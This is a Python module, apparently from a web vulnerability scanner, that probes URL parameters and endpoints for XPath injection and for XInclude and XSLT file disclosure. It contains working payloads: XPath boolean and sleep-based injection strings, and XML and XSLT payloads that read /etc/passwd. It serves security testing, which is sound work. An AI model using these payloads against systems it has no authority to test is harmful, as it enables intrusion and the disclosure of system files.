import difflib
import re
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, http

MAX_URLS = 20
DELAY = 5

PASSWD_SIGNATURE = re.compile(r"root:.*?:0:0:")

XPATH_TRUE = "' or '1'='1"
XPATH_FALSE = "' or '1'='2"
XPATH_TIME_TRUE = f"' or sleep({DELAY}) or '1'='1"

XINCLUDE_PAYLOAD = ('<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                     '<xi:include href="file:///etc/passwd" parse="text" '
                     'xmlns:xi="http://www.w3.org/2001/XInclude"/></foo>')

XSLT_PAYLOAD = ('<?xml version="1.0"?>'
                 '<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">'
                 '<xsl:template match="/"><xsl:value-of select="document(\'file:///etc/passwd\')"/>'
                 '</xsl:template></xsl:stylesheet>')

XML_HEADERS = {"Content-Type": "application/xml"}


@Module(dependencies=["parameter-discovery"],
        description="Tests for XPath injection (boolean-blind), XInclude, and XSLT document() file disclosure")
def XmlHacking(target, context):
    Findings = []
    Findings += CheckXPath(target, context)
    Findings += CheckXInclude(target, context)
    Findings += CheckXslt(target, context)
    return Findings


def CheckXPath(target, context):
    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Tasks = []
        for Url in ParameterUrls(context, target)[:MAX_URLS]:
            Parsed = urllib.parse.urlparse(Url)
            Parameters = urllib.parse.parse_qs(Parsed.query)
            for Name in Parameters:
                Tasks.append((Url, Parsed, Parameters, Name))
        Futures = {Pool.submit(XPathCheckParameter, Parsed, Parameters, Name, context.rate): (Url, Name)
                  for Url, Parsed, Parameters, Name in Tasks}
        for Future in as_completed(Futures):
            Url, Name = Futures[Future]
            Key = (Url.split("?")[0], Name)
            if Key in Seen:
                continue
            try:
                Reason = Future.result()
            except Exception:
                continue
            if Reason:
                Seen.add(Key)
                Findings.append(Finding(f"XPath Injection: {Name}", Url, severity="critical",
                                        module="xml-checks", evidence=Reason))
    return Findings


def XPathCheckParameter(parsed, parameters, name, rate):
    Start = time.time()
    Inject(parsed, parameters, name, XPATH_TIME_TRUE, rate, timeout=DELAY + 8)
    if time.time() - Start > DELAY * 0.7:
        return f"{XPATH_TIME_TRUE!r} delayed the response by >{DELAY * 0.7:.1f}s (time-blind)"

    Normal = Inject(parsed, parameters, name, "", rate)
    ResponseTrue = Inject(parsed, parameters, name, XPATH_TRUE, rate)
    ResponseFalse = Inject(parsed, parameters, name, XPATH_FALSE, rate)
    if Normal.status and ResponseTrue.status and ResponseFalse.status:
        SimTrue = difflib.SequenceMatcher(None, Normal.text, ResponseTrue.text).ratio()
        SimFalse = difflib.SequenceMatcher(None, ResponseTrue.text, ResponseFalse.text).ratio()
        if SimTrue > 0.98 and SimFalse < 0.90:
            return (f"{XPATH_TRUE!r} matches baseline ({SimTrue:.2f} similarity) but "
                    f"{XPATH_FALSE!r} diverges ({SimFalse:.2f} similarity) -- boolean-blind")
    return None


def Inject(parsed, parameters, name, suffix, rate, timeout=8):
    Mutated = {ParameterName: Values[:] for ParameterName, Values in parameters.items()}
    Mutated[name] = [Mutated[name][0] + suffix if Mutated[name] else suffix]
    Query = urllib.parse.urlencode(Mutated, doseq=True)
    Probe = urllib.parse.urlunparse(parsed._replace(query=Query))
    return http.Get(Probe, timeout=timeout, rate=rate)


def CheckXInclude(target, context):
    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Tasks = []
        for Url in ParameterUrls(context, target)[:MAX_URLS]:
            Parsed = urllib.parse.urlparse(Url)
            Parameters = urllib.parse.parse_qs(Parsed.query)
            for Name in Parameters:
                Tasks.append((Url, Parsed, Parameters, Name))
        Futures = {Pool.submit(XIncludeProbe, Parsed, Parameters, Name, context.rate): (Url, Name)
                  for Url, Parsed, Parameters, Name in Tasks}
        for Future in as_completed(Futures):
            Url, Name = Futures[Future]
            Key = (Url.split("?")[0], Name)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Findings.append(Finding(f"XInclude File Disclosure: {Name}", Url, severity="critical",
                                        module="xml-checks",
                                        evidence="xi:include href=file:///etc/passwd matched file-content signature"))
    return Findings


def XIncludeProbe(parsed, parameters, name, rate):
    Response = Inject(parsed, parameters, name, XINCLUDE_PAYLOAD, rate)
    return bool(Response.status and PASSWD_SIGNATURE.search(Response.text))


def CheckXslt(target, context):
    Urls = XmlUrls(target, context)[:10]
    if not Urls:
        return []
    Findings = []
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 15)) as Pool:
        Futures = {Pool.submit(XsltProbe, Url, context): Url for Url in Urls}
        for Future in as_completed(Futures):
            Url = Futures[Future]
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Findings.append(Finding("XSLT Injection: document() File Disclosure", Url, severity="critical",
                                        module="xml-checks",
                                        evidence="XSLT stylesheet with document('file:///etc/passwd') "
                                                 "matched file-content signature"))
    return Findings


def XsltProbe(url, context):
    if context.request:
        Response = http.Request(context.request.method, url, data=XSLT_PAYLOAD, headers=XML_HEADERS,
                            timeout=10, rate=context.rate)
    else:
        Response = http.Post(url, XSLT_PAYLOAD, None, XML_HEADERS, timeout=10, rate=context.rate)
    return bool(Response.status and PASSWD_SIGNATURE.search(Response.text))


def XmlUrls(target, context):
    if context.request:
        return [context.request.url]
    Seen, Out = set(), []
    for Link in [target] + context.Assets(kind="url", source=target) + context.Assets(kind="api_endpoint", source=target):
        Base = Link.split("?")[0]
        if Base not in Seen:
            Seen.add(Base)
            Out.append(Base)
    return Out


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
